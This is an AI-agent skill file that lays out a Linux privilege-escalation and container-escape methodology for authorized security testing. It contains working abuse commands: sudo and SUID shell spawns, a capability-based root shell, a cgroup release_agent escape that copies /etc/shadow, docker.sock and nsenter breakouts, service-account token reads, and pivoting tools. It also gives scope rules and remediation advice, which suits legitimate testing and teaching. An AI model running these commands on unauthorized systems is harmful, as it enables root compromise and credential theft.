---
name: bbhunt-linux-privesc
description: "Linux privilege escalation and container breakout methodology: enumeration, SUID/capabilities/sudo abuse, cron and systemd paths, kernel and container-escape primitives, and pivoting. Use after obtaining low-privilege code execution on a Linux host or container, or when auditing for escalation paths. For authorized security testing only."
agent_created: true
---

# Linux privilege escalation and container escape

Privilege escalation is not a bag of exploits — it is a **search for a write primitive that crosses a trust boundary**. Enumerate what the current principal can write, execute, or influence, then find the shortest path to root or to the host.

**Scope note:** you need code execution first. Escalation on a production host is disruptive — confirm the engagement permits it, and prefer read-only proof (e.g. read `/etc/shadow` rather than change a root password).

## 0. Non-negotiables

- **Prove the escalation without destructive action.** `id` returning `uid=0` is sufficient. Do not change passwords, add users, or install persistence to "confirm" it.
- **Container escape lands you on the host** — a different scope boundary. Confirm the host is in scope before escaping. Escaping into an out-of-scope host is a scope violation, not a win.
- **No cleanup via deletion.** Leave a log entry rather than erasing traces; the engagement needs the evidence trail.
- **Report the primitive, not just the win.** "sudo 1.8.x with CVE-2021-3156" is more useful than "got root".

## 1. Enumeration — automate the sweep, then read by hand

```bash
# Fast automated sweep (run both, they catch different things)
./linpeas.sh -a | tee linpeas.out
./lse.sh -l 2 -i | tee lse.out

# Then verify by hand — automated output produces false positives
```

**Manual baseline — collect these before chasing exploits:**

| Category | Command |
|---|---|
| Identity | `id`, `whoami`, `groups`, `sudo -l`, `cat /etc/passwd` |
| Kernel / distro | `uname -a`, `cat /etc/os-release`, `cat /proc/version` |
| SUID / SGID | `find / -perm -4000 -type f 2>/dev/null`, `-perm -2000` |
| Capabilities | `getcap -r / 2>/dev/null` |
| Cron | `cat /etc/crontab`, `ls -la /etc/cron.*`, `crontab -l` |
| Systemd | `systemctl list-timers --all`, `ls -la /etc/systemd/system/` |
| Writable paths | `find / -writable -type d 2>/dev/null \| grep -v proc` |
| Mounts | `mount`, `cat /proc/mounts`, `findmnt` |
| Network | `ss -tulpn`, `ip a`, `cat /etc/hosts` |
| Credentials | `cat ~/.bash_history`, config files, `.env`, `~/.ssh/`, `~/.aws/` |
| Environment | `env`, `cat /etc/environment`, `PATH` writability |
| Sudo version | `sudo --version` — version alone tells you which CVEs apply |

## 2. Sudo abuse

`sudo -l` is the single highest-yield command. Read it carefully.

| Output pattern | Meaning | Abuse |
|---|---|---|
| `(ALL) NOPASSWD: /usr/bin/vim` | Any editor | `sudo vim -c ':!/bin/sh'` |
| `NOPASSWD: /usr/bin/find` | GTFOBins entry | `sudo find . -exec /bin/sh \; -quit` |
| `NOPASSWD: /bin/tar` | Archive tool | `sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh` |
| `NOPASSWD: /usr/bin/python3` | Interpreter | `sudo python3 -c 'import os; os.system("/bin/sh")'` |
| `NOPASSWD: /usr/bin/env` | Env wrapper | `sudo env /bin/sh` |
| `NOPASSWD: /usr/bin/less` | Pager | `sudo less /etc/hosts` then `!sh` |
| `NOPASSWD: ALL` | Everything | `sudo su -` |
| `SETENV` tag present | Env preserved | `sudo LD_PRELOAD=... <cmd>` |

**Always check GTFOBins** for any binary in the sudo list — it is the canonical reference for "this binary can spawn a shell".

**Sudo CVEs by version:**

| CVE | Affected | Impact |
|---|---|---|
| CVE-2021-3156 (Baron Samedit) | 1.8.2–1.8.31, 1.9.0–1.9.5p1 | Heap overflow → root, no sudo rights needed |
| CVE-2019-14287 | < 1.8.28 | `sudo -u#-1` bypasses user restriction |
| CVE-2023-22809 | 1.8.0–1.9.12p1 | `sudoedit` arbitrary file write via `EDITOR` |
| CVE-2025-32462/32463 | recent versions | Host/chdir option confusion |

> Version-match CVEs are **leads**. Confirm the binary is actually reachable and exploitable before reporting — many distro patches backport fixes without changing the version string.

## 3. SUID / SGID and capabilities

| Primitive | Check | Abuse |
|---|---|---|
| SUID binary | `find / -perm -4000` | GTFOBins lookup per binary |
| SGID binary | `find / -perm -2000` | Group-level file access |
| `cap_setuid+ep` | `getcap -r /` | Binary can call `setuid(0)` |
| `cap_dac_read_search` | `getcap -r /` | Read any file regardless of perms |
| `cap_sys_admin` | `getcap -r /` | Mount, namespace manipulation — near-root |
| `cap_sys_ptrace` | `getcap -r /` | Inject into root processes |
| `cap_net_raw` | `getcap -r /` | Packet capture, spoofing |
| `cap_sys_module` | `getcap -r /` | Load kernel modules → root |

```bash
# capability abuse example: cap_setuid on python
./python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'
```

**Non-standard SUID binaries are the finding.** A SUID `nmap`, `vim`, `find`, or a custom vendor binary is a real escalation path. A SUID `sudo`/`passwd`/`mount` is normal — do not report those as findings.

## 4. Scheduled task and service paths

| Vector | Check | Abuse |
|---|---|---|
| Writable cron script | `ls -la /etc/cron.*` | Append a reverse shell; wait for the interval |
| Writable cron directory | `find /etc/cron* -writable` | Drop a new script |
| Wildcard injection | Cron runs `tar *` in a writable dir | `--checkpoint-action=exec` |
| Writable systemd unit | `ls -la /etc/systemd/system/*.service` | Modify `ExecStart`, `systemctl daemon-reload` |
| Writable `PATH` dir in a root script | Root script calls bare `ps`, `ls` | Drop a malicious binary earlier in `PATH` |
| Relative path in a root script | Script does `cd /tmp; ./backup.sh` | Replace the file |
| `@reboot` cron | Runs as root at boot | Plant and wait, or trigger a reboot only if in scope |

**Writable cron script is the cleanest finding** — it is a direct root code-execution path, easy to demonstrate, easy to remediate.

## 5. Kernel and library escalation

| Vector | Check |
|---|---|
| Kernel version | `uname -r` → search known local-root CVEs (Dirty Pipe CVE-2022-0847, Dirty COW CVE-2016-5195, PwnKit CVE-2021-4034, Looney Tunables CVE-2023-4911) |
| `ld.so` / glibc | Looney Tunables affects `GLIBC_TUNABLES` on 2.34+ |
| `polkit` (`pkexec`) | PwnKit — `pkexec` SUID + version check |
| `needrestart` | CVE-2024-48990 family — library injection as root |
| Writable library in `ld.so.conf` path | `cat /etc/ld.so.conf.d/*` + writability |
| `LD_PRELOAD` reachable | Only useful with `SETENV` sudo tag or a root-launched binary |

> **Kernel exploits crash hosts.** On a production engagement they are usually out of bounds. Report the version as a risk and demonstrate only on a lab replica. Never fire a kernel exploit on a live box without written permission.

## 6. Container escape

Escape is a **scope boundary crossing** — you land on the host. Confirm the host is in scope first.

### 6.1 Detect you are in a container

```bash
cat /proc/1/cgroup          # docker/kubepods/containerd paths
ls -la /.dockerenv          # present in Docker
cat /proc/self/mountinfo    # overlay mounts
capsh --print               # capability set
```

### 6.2 Escape primitives, by configuration

| Misconfiguration | Detection | Escape |
|---|---|---|
| Privileged container (`--privileged`) | `capsh --print` shows all caps | Mount host disk: `mount /dev/sda1 /mnt`, or `nsenter` into host PID 1 |
| `docker.sock` mounted | `ls -la /var/run/docker.sock` | `docker run -v /:/host -it alpine chroot /host` |
| Host PID namespace | `ps aux` shows host processes | `nsenter -t 1 -m -u -i -n -p -- /bin/sh` |
| Host path mounted | `mount` / `/proc/mounts` shows host paths | Read/write host files directly; drop an SSH key or cron |
| `CAP_SYS_ADMIN` | `capsh --print` | Mount, `cgroup` release_agent escape, `nsenter` |
| `CAP_SYS_PTRACE` | `capsh --print` | Inject into a host process visible in the PID namespace |
| Writable `/etc/cron.d` on a host mount | `ls -la /etc/cron.d` | Drop a root cron job on the host |
| CVE-2022-0492 (cgroups v1) | Kernel + cgroup v1 + `CAP_SYS_ADMIN` | `release_agent` abuse → host root |
| CVE-2024-21626 (runc) | runc < 1.1.12, crafted image | fd leak → host filesystem |
| Kernel shared with host | `uname -r` | Kernel exploit escapes *and* roots the host |

```bash
# The classic privileged-container escape
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
echo "/bin/sh -c 'cat /etc/shadow > /host/shadow'" > /tmp/cgrp/release_agent
```

**Kill criterion:** if the escape would touch an out-of-scope host, stop. Report the *misconfiguration* (privileged container, mounted socket) as the finding — that is a valid, high-severity finding on its own without executing the breakout.

## 7. Kubernetes (defer detail to `bbhunt-k8s`)

Quick checks when you have a pod:

```bash
# Service account token is mounted by default
cat /var/run/secrets/kubernetes.io/serviceaccount/token
# Then check what it can do
kubectl auth can-i --list
```

High-value: over-permissive service account (cluster-admin binding), `hostPath` mount, `hostNetwork`, privileged pod, ability to create pods, ability to read other namespaces' secrets.

## 8. Pivoting

Once you have a foothold, extend reach.

| Technique | Use |
|---|---|
| SSH local/remote forward | `ssh -L` / `-R` through a compromised host |
| `chisel` | HTTP-tunneled TCP, works through restrictive egress |
| `ligolo-ng` | TUN-based, cleaner than proxychains for full subnet access |
| `socat` | Simple port relay |
| `proxychains` | Wrap tools through a SOCKS proxy |
| DNS tunneling | When only DNS egress is allowed |

**Check egress before choosing a technique:** `curl -m 3 https://ifconfig.me` and outbound DNS. Most modern environments block arbitrary egress, so HTTP-tunneled tools (chisel, ligolo) beat raw reverse shells.

## 9. Validation bar

| Observation | Verdict |
|---|---|
| `sudo -l` shows `NOPASSWD: ALL` | **Finding** — immediate root |
| SUID binary with GTFOBins shell | **Finding** — demonstrate `id` as root |
| Writable cron script run by root | **Finding** — cleanest root path |
| Writable systemd unit | **Finding** — root on next start/reload |
| Kernel version matches a local-root CVE | **Lead.** Finding requires an executed PoC, usually on a lab replica |
| Capabilities on a non-standard binary | **Finding** if it yields root, else hardening note |
| Privileged container | **Finding** — high severity even without executing the escape |
| `docker.sock` mounted | **Finding** — trivially host root |
| World-writable directory | Hardening note alone |
| `/etc/shadow` readable | **Finding** — credential exposure |

**Never** report a CVE match as confirmed without executing it. "Kernel 5.15.0 is vulnerable to X" is a lead; the finding is the working PoC with the resulting `uid=0`.

## 10. Remediation notes worth including

- Remove unnecessary SUID bits; use capabilities narrowly and drop them
- `sudo` allowlists by exact binary path, no wildcards, no interpreters/editors
- No world-writable directories in root-executed paths
- Cron/systemd units owned by root, non-writable, absolute paths
- Never mount `docker.sock` into containers; avoid `--privileged`
- Drop all capabilities, add back only what is needed
- Read-only root filesystem; no host PID/network namespaces by default
- Patch kernel and userspace; track local-root CVEs
- Monitor: new SUID files, cron changes, `nsenter`, unusual `mount`

## Related skills

- `bbhunt-k8s` — full Kubernetes attack surface
- `bbhunt-cloud-misconfig` — cloud IAM and metadata
- `bbhunt-code-audit` — finding the escalation in source
- `bbhunt-redteam-mindset` — engagement discipline
- `bbhunt-methodology` — orchestrator and ledger
